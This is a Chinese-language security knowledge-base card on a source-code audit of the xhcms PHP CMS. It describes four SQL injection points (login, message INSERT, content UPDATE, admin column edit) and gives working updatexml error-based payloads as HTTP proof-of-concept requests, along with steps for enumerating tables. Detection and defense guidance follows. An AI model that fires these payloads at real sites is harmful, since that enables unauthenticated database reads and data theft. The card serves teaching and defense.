---
id: web-generic-sqli-xhcms-multi-point-updatexml-error-injection
title: xhcms 白盒审计：登录/留言/内容/栏目编辑四处拼接 SQL，updatexml 报错回显读库（含 addslashes 后未过滤 UPDATE）
type: scenario
domain: web
path: web/generic/sqli
technique: xhcms-multi-point-updatexml-error-injection
aliases:
- xhcms SQL注入
- xhcms 代码审计
- xhcms 留言板注入
- addslashes 数字上下文注入
- UPDATE content hit 注入
- updatexml 报错注入 四处
tags:
- sqli
- php
- mysql
- updatexml
- error-based
- source-audit
- cms
- insert-injection
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V716
  verified_at: '2026-11-14T01:52:43+08:00'
  notes: 已对照原文及图 1-40 核对：login/submit/content(update hit)/editcolumn 四处源码与回显（图 31-40）、general log 图 36 均与卡一致；未本机复跑。
---

## 一句话结论

xhcms 有四处把请求参数直接拼进 SQL 且把 `mysql_error()` 回显到页面：后台登录 `manage` 查询的 POST `user`（无需登录即可注入）、留言提交对 `interaction` 表的 INSERT（多个 VALUES 字段全裸拼）、内容页 `content` 的 `cid`（SELECT 用了 `addslashes`，但紧接着的 `UPDATE content SET hit = hit+1 WHERE id=$id` 未过滤，数字上下文注入）、后台栏目编辑 `nav` 查询的 GET `id`/`type`。四处均可直接用 `updatexml(1,concat(0x7e,(select ...),0x7e),1)` 在报错信息里读出 `root@localhost` 等数据。

## 原理

- **登录点（/admin/files/login.php）**：`$user=$_POST['user']; $query="SELECT * FROM manage WHERE user='$user'"; $result = mysql_query($query) or die('SQL语句有误: '.mysql_error());`。密码校验在查询结果之后，注入发生在认证之前，所以攻击者不需要任何账号；`or die(...mysql_error())` 把 SQL 报错原文写进响应，是报错注入的完美出口。`user=11' and (updatexml(...))-- +` 用 `-- `（带空格）注释掉尾部单引号，`+` 只是便于 URL 传输。
- **留言点（/files/submit.php）**：`INSERT INTO interaction (type,xs,cid,name,mail,url,touxiang,shebei,ip,content,tz,date) VALUES ('$type','$xs','$cid','$name','$mail',...)`，每个字段都直接拼接，`@mysql_query($query) or die('新增错误: '.mysql_error())` 回显错误。把 `mail` 构造成 `' or updatexml(1,concat(0x7e,(version())),0) or '`，既闭合字符串又不破坏 `VALUES(...)` 的语法；文中 MySQL general log 截图（inet 日志）直接显示了带 `updatexml` 的 INSERT 语句落地，证明注入进入了 INSERT。
- **内容页（/files/content.php）**：第 8-9 行 `$id=addslashes($_GET['cid']); $query="SELECT * FROM content WHERE id='$id'";` 看似已经处理引号；但第 20 行 `$query="UPDATE content SET hit = hit+1 WHERE id=$id";` 用的是同一个人 `$id` 且**没有引号包裹**。`addslashes` 只转义引号，对 `1 and (updatexml(...))` 这种数字上下文注入完全无效，报错信息「修改错误」正来自这行 UPDATE 的 `or die()`。
- **栏目编辑（/admin/files/editcolumn.php）**：`$id=$_GET['id']; $type=$_GET['type'];` 之后 `SELECT * FROM nav WHERE id='$id'` 全裸拼接，`type=1` 走 nav 分支；文件顶部 `require '../inc/checklogin.php'`，所以这一点需要后台会话，但同等权限下仍是完整注入。
- **为什么 updatexml 能回显**：`updatexml(XML_document, XPath_string, new_value)` 的第二参数必须是合法 XPath；把 `concat(0x7e, (select ...), 0x7e)` 传进去会产生 `~结果~` 形式的非法 XPath，MySQL 在 `XPATH syntax error` 错误消息中回显这段字符串。`0x7e` 是 `~`，用作结果边界，便于从页面/日志中正则提取。
- **为什么这些点常见于老 PHP CMS**：`mysql_query` + 字符串拼接 + `or die(mysql_error())` 是 PHP 5 时代的典型写法；waf/框架层缺失时，登录、留言、内容、后台编辑都会各自独立成注入点，修一处不等于修全部。

## 触发条件

- 目标部署 xhcms（目录形如 `/cms/xhcms/`）。
- 登录点与前台留言/内容页无需登录即可访问；editcolumn 需后台权限。
- PHP 使用 `mysql_*` 扩展（PHP 5.x），且 `display_errors`/`mysql_error()` 输出可被攻击者看到。
- 未部署能拦截 `updatexml`/`extractvalue` 或报错注入特征串的 WAF。

## 利用步骤

1. 登录点报错读用户：
   `POST /cms/xhcms/admin/?r=login`
   `user=11' and (updatexml(1,concat(0x7e,(select user()),0x7e),1))-- +&password=11&login=yes`
   页面回显 `SQL语句有误: XPATH syntax error: '~root@localhost~'`。
2. 留言板 INSERT 注入：
   `POST /cms/xhcms/?r=submit&type=message`
   `cid=1&name=1&mail=' or updatexml(1,concat(0x7e,(version())),0) or '&url=http%3A%2F%2F1&content=test&save=1&randcode=&jz=1&tz=1`
   回显 `SQL语句有误: XPATH syntax error: '~5.5.53'`；general log 可见完整 INSERT 语句。
3. 内容页数字上下文注入：
   `GET /cms/xhcms/?r=content&cid=1 and (updatexml(1,concat(0x7e,(select user()),0x7e),1))`
   回显 `修改错误: XPATH syntax error: '~root@localhost~'`。
4. 后台栏目编辑注入（需已登录后台）：
   `GET /cms/xhcms/admin/?r=editcolumn&type=1&id=1' and (updatexml(1,concat(0x7e,(select user()),0x7e),1))-- +`
   回显 `SQL语句有误: XPATH syntax error: '~root@localhost~'`。
5. 按需枚举：把 `(select user())` 换成 `(select group_concat(table_name) from information_schema.tables where table_schema=database())` 或 `columns` 查询，配合 `limit 0,1` 逐条读出表/列/数据。

## PoC

```http
POST /cms/xhcms/admin/?r=login HTTP/1.1
Content-Type: application/x-www-form-urlencoded

user=11' and (updatexml(1,concat(0x7e,(select user()),0x7e),1))-- +&password=11&login=yes
```

```http
POST /cms/xhcms/?r=submit&type=message HTTP/1.1
Content-Type: application/x-www-form-urlencoded

cid=1&name=1&mail=' or updatexml(1,concat(0x7e,(version())),0) or '&url=http%3A%2F%2F1&content=test&save=1&randcode=&jz=1&tz=1
```

```http
GET /cms/xhcms/?r=content&cid=1%20and%20(updatexml(1,concat(0x7e,(select%20user()),0x7e),1)) HTTP/1.1
```

```http
GET /cms/xhcms/admin/?r=editcolumn&type=1&id=1%27%20and%20(updatexml(1,concat(0x7e,(select%20user()),0x7e),1))%20--+ HTTP/1.1
```

说明：payload 与文中截图一致（登录、留言、内容、栏目编辑均回显 `~root@localhost~`，留言点回显版本 `~5.5.53`）；未在本机复跑。

## 变体与关联

- [[web-generic-sqli-error-based-extraction]]：updatexml/extractvalue 报错注入的基础原理与 extraction 语法；本卡是其在一个真实 CMS 上多处落地点的组合。
- [[web-generic-sqli-insert-visible-field-function-readback]]：INSERT 语句注入时如何把函数结果放进可见字段/报错；本卡留言点是 `INSERT ... VALUES` 内用 `or updatexml(...) or ` 保持语法。
- [[web-generic-sqli-php-multi-param-concat-backslash-cross-boundary]]：PHP 多参数拼接与反斜杠跨边界；本卡内容是 addslashes 后另一条 UPDATE 未过滤的变体。
- 变体：登录点也可用 `extractvalue(1,concat(0x7e,(select ...)))`；留言点若 `mysql_error` 不回显，可改用时间盲注；content.php 的 SELECT 被 addslashes 挡住时，注入点是后面的 UPDATE，不要只盯 SELECT。
- 边界：需要 PHP `mysql_*`/错误回显；现代 PHP 7+ 已移除 `mysql_*`；参数化查询或统一错误页会使整链失效。

## 检测与防御

- 检测：请求参数出现 `updatexml(`、`extractvalue(`、`concat(0x7e`、`-- +` 等特征；响应体出现 `XPATH syntax error` 或 `SQL语句有误/新增错误/修改错误` 等中文错误前缀。
- 检测：留言/登录接口的 SQL 错误率异常升高；同一 IP 对 `admin/?r=login`、`?r=submit`、`?r=content`、`admin/?r=editcolumn` 的顺序探测。
- 防御：全部改用 PDO/预处理参数化查询；禁止把 `mysql_error()` 输出到响应，统一错误页并记录服务端日志；对 `information_schema` 访问与报错函数做 WAF 规则；升级到受维护的 PHP 版本/框架。
- 响应：排查同 IP 的后续 UNION/盲注枚举；检查 `manage` 表是否被拖取、后台是否被登录；轮换数据库与后台凭据。
